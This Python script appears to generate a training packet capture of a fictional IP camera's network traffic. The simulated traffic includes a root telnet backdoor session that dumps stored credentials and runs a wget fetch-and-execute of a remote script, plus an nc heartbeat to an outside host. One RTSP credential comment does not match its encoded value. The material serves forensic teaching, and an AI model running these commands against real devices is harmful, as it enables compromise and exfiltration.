"""
Build ../bench3-mirror.pcapng: about 100 seconds of the bench 3 network,
seen from a mirrored switch port, while a (made-up) ExampleCam200 boots
and runs. Everything is generated here except the HTTPS session, which is
a real TLS 1.3 exchange recorded by capture_tls.py (its keys are kept in
source/ for instructors and are not in the capture).

What happens, in order:
  0 s    the camera boots: DHCP, ARP, NTP, DNS
  ~1 s   HTTPS firmware check with the cloud (encrypted)
  ~2 s   MQTT to the broker in plain text: login, subscribe, telemetry
  ~3 s   SSDP announcements
  ~12 s  a technician's laptop logs in to the web UI (plain HTTP) and
         downloads a snapshot
  ~20 s  the laptop plays the RTSP video stream for a few seconds
  ~31 s  the broker sends the camera a command
  ~45 s  another device on the bench connects to the telnet backdoor on
         port 2323, reads the config, and has the camera download and run
         a script from an outside address
  ~55 s  the camera starts a heartbeat to that address every 10 seconds

The script is a training stand-in: it only writes a marker file and sends
the heartbeat. Needs scapy and Pillow; editcap (Wireshark) converts the
result to pcapng and adds the capture comment.

    python make_capture.py
"""

import datetime as dt
import io
import json
import os
import random
import subprocess

from PIL import Image, ImageDraw
from scapy.all import ARP, BOOTP, DHCP, DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, rdpcap, wrpcap

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "source")
OUT = os.path.join(HERE, "..", "bench3-mirror.pcapng")
START = dt.datetime(2025, 11, 20, 14, 20, 3, tzinfo=dt.timezone.utc).timestamp()
MSS = 1448
rng = random.Random(4471)

CAM = ("192.168.50.23", "02:00:5e:10:04:17")
GW = ("192.168.50.1", "02:00:5e:10:00:01")        # router, DHCP, DNS, NTP
LAPTOP = ("192.168.50.5", "8c:16:45:57:a3:e1")
PI = ("192.168.50.77", "dc:a6:32:4e:91:0c")       # the unknown device
CLOUD, BROKER, OUTSIDE = "203.0.113.50", "203.0.113.51", "198.51.100.9"
SERIAL = "EC2-78578"

PKTS = []  # (time offset in seconds, bytes)


def emit(t, frame):
    for layer in (IP, TCP, UDP):
        if layer in frame:
            for f in ("chksum", "len"):
                frame[layer].fields.pop(f, None)
    PKTS.append((t, bytes(frame)))


def l2(src_ip, dst_ip):
    """MAC addresses for a packet between two IPs (outside hosts are behind the gateway)."""
    macs = {CAM[0]: CAM[1], GW[0]: GW[1], LAPTOP[0]: LAPTOP[1], PI[0]: PI[1]}
    return macs.get(src_ip, GW[1]), macs.get(dst_ip, GW[1])


# --- TCP ----------------------------------------------------------------------

class Conn:
    """One TCP connection with consistent sequence and acknowledgement numbers."""

    def __init__(self, client, cport, server, sport, rtt=0.0006, ttl_server=64):
        self.ip = {"c": client, "s": server}
        self.port = {"c": cport, "s": sport}
        self.seq = {"c": rng.getrandbits(32), "s": rng.getrandbits(32)}
        self.rtt, self.ttl = rtt, {"c": 64, "s": ttl_server}

    def _seg(self, t, side, flags, data=b"", options=None):
        other = "s" if side == "c" else "c"
        smac, dmac = l2(self.ip[side], self.ip[other])
        ack = self.seq[other] if "A" in flags else 0
        p = (Ether(src=smac, dst=dmac) /
             IP(src=self.ip[side], dst=self.ip[other], ttl=self.ttl[side], flags="DF", id=rng.getrandbits(16)) /
             TCP(sport=self.port[side], dport=self.port[other], seq=self.seq[side], ack=ack,
                 flags=flags, window=64240 if side == "c" else 65160, options=options or []))
        if data:
            p = p / Raw(data)
        emit(t, p)
        self.seq[side] = (self.seq[side] + len(data) + (1 if ("S" in flags or "F" in flags) else 0)) % 2 ** 32

    def open(self, t):
        mss = [("MSS", MSS), ("SAckOK", b""), ("NOP", None), ("WScale", 7)]
        self._seg(t, "c", "S", options=mss)
        self._seg(t + self.rtt / 2, "s", "SA", options=mss)
        self._seg(t + self.rtt, "c", "A")
        return t + self.rtt + 0.0002

    def send(self, t, side, data):
        other = "s" if side == "c" else "c"
        chunks = [data[i:i + MSS] for i in range(0, len(data), MSS)]
        for i, chunk in enumerate(chunks):
            self._seg(t, side, "PA" if i == len(chunks) - 1 else "A", chunk)
            t += 0.00012
            if i % 2 == 1 or i == len(chunks) - 1:   # ACK every other segment, like a real stack
                self._seg(t + self.rtt / 2, other, "A")
        return t + self.rtt / 2 + 0.0003

    def close(self, t, side="c"):
        other = "s" if side == "c" else "c"
        self._seg(t, side, "FA")
        self._seg(t + self.rtt / 2, other, "FA")
        self._seg(t + self.rtt, side, "A")
        return t + self.rtt + 0.0002


# --- UDP protocols ---------------------------------------------------------------

def dhcp(t):
    xid = 0x5A3C9177
    cm = bytes.fromhex(CAM[1].replace(":", ""))
    common = [("client_id", b"\x01" + cm), ("hostname", b"ec200"), ("vendor_class_id", b"examplecam200"),
              ("param_req_list", [1, 3, 6, 12, 15, 28, 42])]
    srv = [("server_id", GW[0]), ("lease_time", 86400), ("subnet_mask", "255.255.255.0"), ("router", GW[0]),
           ("name_server", GW[0]), ("domain", b"lab.internal"), ("NTP_server", GW[0])]
    bc = Ether(src=CAM[1], dst="ff:ff:ff:ff:ff:ff") / IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67)
    from_gw = Ether(src=GW[1], dst=CAM[1]) / IP(src=GW[0], dst=CAM[0]) / UDP(sport=67, dport=68)
    emit(t, bc / BOOTP(chaddr=cm, xid=xid, flags=0) / DHCP(options=[("message-type", "discover")] + common + ["end"]))
    emit(t + 0.0021, from_gw / BOOTP(op=2, yiaddr=CAM[0], siaddr=GW[0], chaddr=cm, xid=xid) /
         DHCP(options=[("message-type", "offer")] + srv + ["end"]))
    emit(t + 0.1043, bc / BOOTP(chaddr=cm, xid=xid) /
         DHCP(options=[("message-type", "request"), ("requested_addr", CAM[0]), ("server_id", GW[0])] + common + ["end"]))
    emit(t + 0.1061, from_gw / BOOTP(op=2, yiaddr=CAM[0], siaddr=GW[0], chaddr=cm, xid=xid) /
         DHCP(options=[("message-type", "ack")] + srv + ["end"]))


def arp_boot(t):
    emit(t, Ether(src=CAM[1], dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=CAM[1], psrc=CAM[0], pdst=CAM[0]))  # gratuitous
    emit(t + 0.01, Ether(src=CAM[1], dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=CAM[1], psrc=CAM[0], pdst=GW[0]))
    emit(t + 0.0108, Ether(src=GW[1], dst=CAM[1]) / ARP(op=2, hwsrc=GW[1], psrc=GW[0], hwdst=CAM[1], pdst=CAM[0]))


def arp_pair(t, asker, target):
    emit(t, Ether(src=asker[1], dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=asker[1], psrc=asker[0], pdst=target[0]))
    emit(t + 0.0007, Ether(src=target[1], dst=asker[1]) /
         ARP(op=2, hwsrc=target[1], psrc=target[0], hwdst=asker[1], pdst=asker[0]))


def dns(t, name, answer):
    sport, txid = rng.randint(40000, 60000), rng.getrandbits(16)
    emit(t, Ether(src=CAM[1], dst=GW[1]) / IP(src=CAM[0], dst=GW[0]) / UDP(sport=sport, dport=53) /
         DNS(id=txid, rd=1, qd=DNSQR(qname=name)))
    emit(t + 0.0164, Ether(src=GW[1], dst=CAM[1]) / IP(src=GW[0], dst=CAM[0]) / UDP(sport=53, dport=sport) /
         DNS(id=txid, qr=1, rd=1, ra=1, qd=DNSQR(qname=name), an=DNSRR(rrname=name, ttl=300, rdata=answer)))


def ssdp(t):
    msg = ("NOTIFY * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nCACHE-CONTROL: max-age=1800\r\n"
           f"LOCATION: http://{CAM[0]}:80/description.xml\r\nNT: upnp:rootdevice\r\nNTS: ssdp:alive\r\n"
           "SERVER: Linux/4.19 UPnP/1.0 ExampleCam200/1.4.2\r\n"
           "USN: uuid:5a3c9177-bc20-4417-8000-02005e100417::upnp:rootdevice\r\n\r\n").encode()
    emit(t, Ether(src=CAM[1], dst="01:00:5e:7f:ff:fa") / IP(src=CAM[0], dst="239.255.255.250", ttl=4) /
         UDP(sport=1900, dport=1900) / Raw(msg))


# --- the HTTPS session (recorded) ----------------------------------------------------

def tls_session(t0):
    pkts = rdpcap(os.path.join(SRC, "tls_raw.pcap"))
    base = float(pkts[0].time)
    client_port = pkts[0][TCP].sport
    for p in pkts:
        t = t0 + (float(p.time) - base)
        tcp = p[TCP]
        from_cam = tcp.sport == client_port
        payload = bytes(tcp.payload)
        opts = [(k, MSS if k == "MSS" else v) for k, v in tcp.options]
        chunks = [payload[i:i + MSS] for i in range(0, len(payload), MSS)] or [b""]
        seq = tcp.seq
        for i, chunk in enumerate(chunks):
            flags = tcp.flags if i == len(chunks) - 1 else (tcp.flags & ~0x08) | 0x10
            src, dst = (CAM[0], CLOUD) if from_cam else (CLOUD, CAM[0])
            smac, dmac = l2(src, dst)
            frame = (Ether(src=smac, dst=dmac) / IP(src=src, dst=dst, ttl=64 if from_cam else 52, flags="DF", id=p[IP].id + i) /
                     TCP(sport=tcp.sport if from_cam else 443, dport=443 if from_cam else tcp.dport,
                         seq=seq, ack=tcp.ack, flags=flags, window=tcp.window, options=opts))
            emit(t + i * 0.000012, frame / Raw(chunk) if chunk else frame)
            seq = (seq + len(chunk)) % 2 ** 32


# --- MQTT ------------------------------------------------------------------------------

def mqtt_str(s):
    b = s.encode() if isinstance(s, str) else s
    return len(b).to_bytes(2, "big") + b


def mqtt_pkt(first_byte, body):
    n, rl = len(body), b""
    while True:
        byte, n = n % 128, n // 128
        rl += bytes([byte | (0x80 if n else 0)])
        if not n:
            break
    return bytes([first_byte]) + rl + body


def publish(topic, payload, retain=False):
    return mqtt_pkt(0x30 | (1 if retain else 0), mqtt_str(topic) + payload.encode())


# --- web UI, snapshot, RTSP ----------------------------------------------------------------

def snapshot_jpeg():
    im = Image.new("RGB", (640, 360), (58, 62, 66))
    d = ImageDraw.Draw(im)
    d.rectangle([0, 250, 640, 360], fill=(92, 78, 60))               # bench top
    for x, w, h, c in [(60, 120, 70, (40, 90, 140)), (230, 90, 110, (30, 30, 30)), (380, 180, 60, (120, 120, 110))]:
        d.rectangle([x, 250 - h, x + w, 250], fill=c)              # equipment
    d.rectangle([250, 160, 300, 175], fill=(200, 60, 40))           # a board
    d.rectangle([0, 0, 640, 22], fill=(0, 0, 0))
    d.text((8, 5), f"BENCH 3   ExampleCam200 {SERIAL}   2025-11-20 14:20:18", fill=(255, 255, 255))
    buf = io.BytesIO()
    im.save(buf, "JPEG", quality=70)
    return buf.getvalue()


LOGIN_PAGE = (b"<!doctype html>\n<html><head><title>ExampleCam200</title></head>\n"
              b"<body><h1>ExampleCam200</h1><p>Firmware 1.4.2</p>\n"
              b"<form action=\"/cgi-bin/login.cgi\" method=\"post\">\n"
              b"<input name=\"user\"> <input name=\"pass\" type=\"password\"> <button>Log in</button>\n"
              b"</form></body></html>\n")


def http_response(status, headers, body=b""):
    h = "".join(f"{k}: {v}\r\n" for k, v in headers)
    return f"HTTP/1.1 {status}\r\n{h}Content-Length: {len(body)}\r\n\r\n".encode() + body


def web_ui(t):
    arp_pair(t - 0.002, LAPTOP, CAM)
    c = Conn(LAPTOP[0], 52114, CAM[0], 80, rtt=0.0005)
    t = c.open(t)
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0"
    t = c.send(t, "c", f"GET / HTTP/1.1\r\nHost: {CAM[0]}\r\nUser-Agent: {ua}\r\nAccept: text/html\r\n\r\n".encode())
    t = c.send(t + 0.004, "s", http_response("200 OK", [("Server", "httpd"), ("Content-Type", "text/html")], LOGIN_PAGE))
    form = b"user=admin&pass=examplecam123"
    t = c.send(t + 2.83, "c", (f"POST /cgi-bin/login.cgi HTTP/1.1\r\nHost: {CAM[0]}\r\nUser-Agent: {ua}\r\n"
                              f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(form)}\r\n"
                              f"Origin: http://{CAM[0]}\r\nReferer: http://{CAM[0]}/\r\n\r\n").encode() + form)
    t = c.send(t + 0.011, "s", http_response("302 Found", [("Server", "httpd"), ("Location", "/live.html"),
                                                           ("Set-Cookie", "session=7f3e91c2a8d04b6e; Path=/")]))
    jpg = snapshot_jpeg()
    t = c.send(t + 0.41, "c", (f"GET /snapshot.jpg HTTP/1.1\r\nHost: {CAM[0]}\r\nUser-Agent: {ua}\r\n"
                              f"Cookie: session=7f3e91c2a8d04b6e\r\nReferer: http://{CAM[0]}/live.html\r\n\r\n").encode())
    t = c.send(t + 0.09, "s", http_response("200 OK", [("Server", "httpd"), ("Content-Type", "image/jpeg")], jpg))
    c.close(t + 1.2, "c")


def rtsp(t):
    url = f"rtsp://{CAM[0]}:8554/stream1"
    auth = "Authorization: Basic YWRtaW46YmVuY2hjYW0xMjM=\r\n"   # admin:examplecam123
    ua = "User-Agent: LibVLC/3.0.21 (LIVE555 Streaming Media v2016.11.28)\r\n"
    sdp = ("v=0\r\no=- 1700000000 1 IN IP4 192.168.50.23\r\ns=ExampleCam200 live\r\nt=0 0\r\n"
           "m=video 0 RTP/AVP 96\r\na=rtpmap:96 H264/90000\r\na=control:trackID=0\r\n").encode()
    c = Conn(LAPTOP[0], 52130, CAM[0], 8554, rtt=0.0005)
    t = c.open(t)

    def req(t, text):
        return c.send(t, "c", text.encode())

    def resp(t, text, body=b""):
        return c.send(t + 0.002, "s", text.encode() + body)

    t = req(t, f"OPTIONS {url} RTSP/1.0\r\nCSeq: 2\r\n{ua}\r\n")
    t = resp(t, "RTSP/1.0 200 OK\r\nCSeq: 2\r\nPublic: OPTIONS, DESCRIBE, SETUP, TEARDOWN, PLAY\r\n\r\n")
    t = req(t, f"DESCRIBE {url} RTSP/1.0\r\nCSeq: 3\r\n{ua}Accept: application/sdp\r\n\r\n")
    t = resp(t, "RTSP/1.0 401 Unauthorized\r\nCSeq: 3\r\nWWW-Authenticate: Basic realm=\"ExampleCam200\"\r\n\r\n")
    t = req(t, f"DESCRIBE {url} RTSP/1.0\r\nCSeq: 4\r\n{auth}{ua}Accept: application/sdp\r\n\r\n")
    t = resp(t, f"RTSP/1.0 200 OK\r\nCSeq: 4\r\nContent-Base: {url}/\r\nContent-Type: application/sdp\r\n"
                f"Content-Length: {len(sdp)}\r\n\r\n", sdp)
    t = req(t, f"SETUP {url}/trackID=0 RTSP/1.0\r\nCSeq: 5\r\n{auth}{ua}Transport: RTP/AVP;unicast;client_port=50000-50001\r\n\r\n")
    t = resp(t, "RTSP/1.0 200 OK\r\nCSeq: 5\r\nTransport: RTP/AVP;unicast;client_port=50000-50001;server_port=5004-5005\r\n"
                "Session: 7A3C91F2;timeout=60\r\n\r\n")
    t = req(t, f"PLAY {url}/ RTSP/1.0\r\nCSeq: 6\r\n{auth}{ua}Session: 7A3C91F2\r\nRange: npt=0.000-\r\n\r\n")
    t = resp(t, f"RTSP/1.0 200 OK\r\nCSeq: 6\r\nSession: 7A3C91F2\r\nRTP-Info: url={url}/trackID=0;seq=1;rtptime=0\r\n\r\n")
    # A few seconds of "video": RTP packets with filler payloads.
    seq, ts_rtp = 1, 0
    for i in range(75):
        rtp = (bytes([0x80, 0x60 | (0x80 if i % 3 == 2 else 0)]) + seq.to_bytes(2, "big") + ts_rtp.to_bytes(4, "big") +
               (0x5A3C9177).to_bytes(4, "big") + bytes([0x7C, 0x85 if i % 3 == 0 else 0x05]) + rng.randbytes(1100))
        emit(t + i * 0.0333 / 3, Ether(src=CAM[1], dst=LAPTOP[1]) / IP(src=CAM[0], dst=LAPTOP[0]) /
             UDP(sport=5004, dport=50000) / Raw(rtp))
        seq += 1
        if i % 3 == 2:
            ts_rtp += 3000
    t += 75 * 0.0333 / 3 + 0.4
    t = req(t, f"TEARDOWN {url}/ RTSP/1.0\r\nCSeq: 7\r\n{auth}{ua}Session: 7A3C91F2\r\n\r\n")
    t = resp(t, "RTSP/1.0 200 OK\r\nCSeq: 7\r\n\r\n")
    c.close(t + 0.01, "c")


# --- the telnet session and what follows ---------------------------------------------------

DEVICE_CONF = ("# ExampleCam device settings\nmodel=ExampleCam200\nadmin_user=admin\nadmin_pass=examplecam123\n"
               "cloud_url=https://cloud.examplecam.example/api/v1\ncloud_api_key=ECK-EXAMPLE-4f2a9c7e1d8b6035\n"
               "stream_port=8554\n")

STAND_IN = (
    "#!/bin/sh\n"
    "# TRAINING STAND-IN (reverse_engineering_notes, examplecam-network-triage).\n"
    "# A real attacker's script would go here. This one only leaves a marker\n"
    "# and starts the heartbeat you can see in the capture.\n"
    "echo \"$(date) u.sh ran\" > /tmp/.u_marker\n"
    "while true; do\n"
    "  echo \"EC2-78578 $(cat /usr/share/examplecam/VERSION) up\" | nc 198.51.100.9 4444\n"
    "  sleep 10\n"
    "done\n"
)


def telnet(t):
    arp_pair(t - 0.003, PI, CAM)
    c = Conn(PI[0], 41766, CAM[0], 2323, rtt=0.0007)
    t = c.open(t)
    t = c.send(t + 0.002, "s", b"\xff\xfb\x01\xff\xfb\x03\xff\xfd\x1f")         # WILL ECHO, WILL SGA, DO NAWS
    t = c.send(t + 0.001, "c", b"\xff\xfd\x01\xff\xfd\x03\xff\xfb\x1f\xff\xfa\x1f\x00\x50\x00\x18\xff\xf0")
    t = c.send(t + 0.004, "s", b"\r\n\r\nBusyBox v1.33.1 (2025-10-14 09:12:44 UTC) built-in shell (ash)\r\n\r\n/ # ")
    session = [
        (3.1, "id", "uid=0(root) gid=0(root)"),
        (2.4, "uname -a", "Linux ec200 4.19.232-examplecam #1 PREEMPT Tue Oct 14 09:12:44 UTC 2025 armv7l GNU/Linux"),
        (4.0, "cat /etc/examplecam/device.conf", DEVICE_CONF.rstrip("\n").replace("\n", "\r\n")),
        (6.2, "wget -q -O /tmp/.u http://198.51.100.9/u.sh", None),
        (2.9, "sh /tmp/.u &", "[1] 412"),
        (1.7, "exit", None),
    ]
    for pause, cmd, output in session:
        t += pause
        t = c.send(t, "c", cmd.encode() + b"\r\n")
        if cmd.startswith("wget"):
            t = c.send(t + 0.001, "s", cmd.encode() + b"\r\n")
            t = download(t + 0.003)
            t = c.send(t + 0.002, "s", b"/ # ")
            continue
        if cmd == "exit":
            t = c.send(t + 0.001, "s", b"exit\r\n")
            c.close(t + 0.002, "s")
            return t
        text = cmd + "\r\n" + (output + "\r\n" if output else "") + "/ # "
        t = c.send(t + 0.002, "s", text.encode())
        if cmd.startswith("sh "):
            beacon_start[0] = t + 0.05
    return t


def download(t):
    c = Conn(CAM[0], 39228, OUTSIDE, 80, rtt=0.061, ttl_server=47)
    t = c.open(t)
    t = c.send(t, "c", (f"GET /u.sh HTTP/1.1\r\nHost: {OUTSIDE}\r\nUser-Agent: Wget\r\nConnection: close\r\n\r\n").encode())
    t = c.send(t + 0.03, "s", http_response("200 OK", [("Server", "nginx"), ("Content-Type", "text/x-sh"),
                                                       ("Connection", "close")], STAND_IN.encode()))
    return c.close(t + 0.001, "s")


beacon_start = [None]


def beacons(t, until):
    port = 45310
    while t < until:
        c = Conn(CAM[0], port, OUTSIDE, 4444, rtt=0.062, ttl_server=47)
        tt = c.open(t)
        tt = c.send(tt, "c", f"{SERIAL} 1.4.2 up\n".encode())
        c.close(tt + 0.001, "c")
        port += rng.randint(1, 7)
        t += 10 + rng.uniform(0.01, 0.06)  # sleep 10, plus the time nc takes


# --- assemble ----------------------------------------------------------------------------------

def main():
    end = 100.0
    dhcp(0.412)
    arp_boot(0.531)
    # NTP: one request to the server DHCP handed out, one reply
    sport = rng.randint(40000, 60000)
    now = START + 0.902
    def ntpts(sec):
        return int(sec + 2208988800).to_bytes(4, "big") + int((sec % 1) * 2 ** 32).to_bytes(4, "big")
    req = bytes([0x23, 0, 6, 0xEC]) + b"\x00" * 36 + ntpts(now)
    resp = (bytes([0x24, 2, 6, 0xE9]) + (0x210).to_bytes(4, "big") + (0x380).to_bytes(4, "big") +
            bytes([203, 0, 113, 123]) + ntpts(now - 40) + ntpts(now) + ntpts(now + 0.0004) + ntpts(now + 0.0005))
    emit(0.902, Ether(src=CAM[1], dst=GW[1]) / IP(src=CAM[0], dst=GW[0]) / UDP(sport=sport, dport=123) / Raw(req))
    emit(0.9031, Ether(src=GW[1], dst=CAM[1]) / IP(src=GW[0], dst=CAM[0]) / UDP(sport=123, dport=sport) / Raw(resp))

    dns(1.214, "cloud.examplecam.example", CLOUD)
    tls_session(1.262)

    dns(2.031, "mqtt.examplecam.example", BROKER)
    m = Conn(CAM[0], 48871, BROKER, 1883, rtt=0.058, ttl_server=52)
    t = m.open(2.049)
    connect = mqtt_pkt(0x10, mqtt_str("MQTT") + bytes([4, 0xC2]) + (30).to_bytes(2, "big") +
                       mqtt_str(SERIAL) + mqtt_str("ec200") + mqtt_str("examplecam123"))
    t = m.send(t, "c", connect)
    t = m.send(t + 0.002, "s", mqtt_pkt(0x20, b"\x00\x00"))
    t = m.send(t, "c", mqtt_pkt(0x82, (1).to_bytes(2, "big") + mqtt_str(f"examplecam/{SERIAL}/cmd") + b"\x01"))
    t = m.send(t + 0.002, "s", mqtt_pkt(0x90, (1).to_bytes(2, "big") + b"\x01"))
    t = m.send(t, "c", publish(f"examplecam/{SERIAL}/status", "online", retain=True))

    ssdp(3.118)
    ssdp(3.219)

    web_ui(12.36)
    rtsp(20.05)

    # Telemetry every 10 s, and one command from the broker.
    uptime, temp = 12, 41.8
    tt = 12.04
    while tt < end:
        temp += rng.uniform(-0.2, 0.3)
        payload = json.dumps({"uptime": uptime, "temp_c": round(temp, 1), "stream": tt > 20.05 and tt < 26,
                              "fw": "1.4.2", "rssi": rng.randint(-58, -51)}, separators=(",", ":"))
        m.send(tt, "c", publish(f"examplecam/{SERIAL}/telemetry", payload))
        if 31 < tt + 10 and tt < 31:
            m.send(31.27, "s", publish(f"examplecam/{SERIAL}/cmd", json.dumps({"cmd": "set_interval", "value": 10})))
        tt += 10.0 + rng.uniform(-0.01, 0.01)
        uptime += 10

    telnet(45.42)
    beacons(beacon_start[0], end)

    PKTS.sort(key=lambda x: x[0])
    raw_out = os.path.join(HERE, "_tmp.pcap")
    frames = []
    for t, b in PKTS:
        f = Ether(b)
        f.time = START + t
        frames.append(f)
    wrpcap(raw_out, frames)
    subprocess.run(["editcap", "-F", "pcapng", "--capture-comment",
                    "Bench 3 switch, mirror of all ports, during an ExampleCam200 reboot (ticket #4471 follow-up). -jlee",
                    raw_out, OUT], check=True)
    os.remove(raw_out)
    print(f"Wrote {os.path.normpath(OUT)}: {len(PKTS)} packets, {PKTS[-1][0]:.1f} s")


if __name__ == "__main__":
    main()
